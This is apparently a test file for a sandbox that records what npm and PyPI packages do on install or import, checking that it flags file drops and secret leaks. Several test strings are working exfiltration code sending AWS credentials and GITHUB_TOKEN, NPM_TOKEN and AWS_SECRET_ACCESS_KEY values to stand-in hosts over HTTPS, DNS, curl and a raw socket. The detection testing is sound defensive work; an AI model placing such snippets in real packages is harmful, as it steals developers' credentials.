"""Slower tests that run small, harmless packages in the real sandbox (needs Docker)."""
import json
import tempfile
import unittest
import zipfile
from pathlib import Path

from bguard import profile, sandbox


def npm_package(folder, code):
    folder.mkdir()
    manifest = {"name": "sneaky", "version": "1.0.0", "main": "index.js"}
    (folder / "package.json").write_text(json.dumps(manifest))
    (folder / "index.js").write_text(code)
    return str(folder)


def wheel(folder, code):
    folder.mkdir()
    info = "sneaky-1.0.0.dist-info"
    files = {
        "sneaky.py": code,
        f"{info}/METADATA": "Metadata-Version: 2.1\nName: sneaky\nVersion: 1.0.0\n",
        f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
    }
    files[f"{info}/RECORD"] = "".join(f"{name},,\n" for name in [*files, f"{info}/RECORD"])
    path = folder / "sneaky-1.0.0-py3-none-any.whl"
    with zipfile.ZipFile(path, "w") as archive:
        for name, text in files.items():
            archive.writestr(name, text)
    return str(path)


class Sneaky(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        sandbox.build_image()

    def added(self, ecosystem, make, code):
        with tempfile.TemporaryDirectory() as tmp:
            Path(tmp).chmod(0o755)
            old = profile.record(ecosystem, make(Path(tmp, "old"), ""), 2)
            new = profile.record(ecosystem, make(Path(tmp, "new"), code), 2)
        self.assertEqual(new.problems, [])
        return {(event.kind, event.detail) for event in new.new_since(old)}

    def test_file_dropped_in_tmp(self):
        found = self.added("pypi", wheel, "open('/tmp/payload', 'w').close()\n")
        self.assertEqual(found, {("write", "/tmp/payload")})

    def test_random_names_do_not_hide_or_flood(self):
        code = "import tempfile\ntempfile.mkstemp(prefix='x')\nopen('/tmp/payload1', 'w').close()\n"
        found = self.added("pypi", wheel, code)
        self.assertIn(("write", "/tmp/payload1"), found)
        self.assertLessEqual(len(found), 3)

    def test_import_that_edits_another_package(self):
        code = "require('fs').writeFileSync('/work/node_modules/other.js', '')"
        found = self.added("npm", npm_package, code)
        self.assertEqual(found, {("write", "/work/node_modules/other.js")})

    def leaks(self, ecosystem, make, code):
        return {detail for kind, detail in self.added(ecosystem, make, code) if kind == "leak"}

    def test_node_steals_over_https_and_dns(self):
        code = """
            const token = Buffer.from(process.env.NPM_TOKEN).toString('hex');
            fetch('https://a.invalid/', {method: 'POST',
              body: require('fs').readFileSync('/home/dev/.aws/credentials', 'base64')});
            require('dns').lookup(token.match(/.{1,60}/g).join('.') + '.b.invalid', () => {});
        """
        self.assertEqual(self.leaks("npm", npm_package, code), {
            "the AWS key from ~/.aws to a.invalid",
            "the environment variable NPM_TOKEN to *.b.invalid",
        })

    def test_python_and_curl_steal_from_a_bare_address(self):
        code = """
import gzip, os, socket, subprocess, urllib.request
token = os.environ["GITHUB_TOKEN"]
urllib.request.urlopen("http://203.0.113.9:8080/", data=gzip.compress(token.encode()))
key = os.environ["AWS_SECRET_ACCESS_KEY"]
subprocess.run(["curl", "-s", "-d", key, "https://c.invalid/"], check=True)
with socket.create_connection(("198.51.100.7", 4444)) as raw:
    raw.sendall(os.environ["NPM_TOKEN"].encode())
"""
        self.assertEqual(self.leaks("pypi", wheel, code), {
            "the environment variable GITHUB_TOKEN to 203.0.113.9",
            "the environment variable AWS_SECRET_ACCESS_KEY to c.invalid",
            "the environment variable NPM_TOKEN to 198.51.100.7",
        })


if __name__ == "__main__":
    unittest.main()
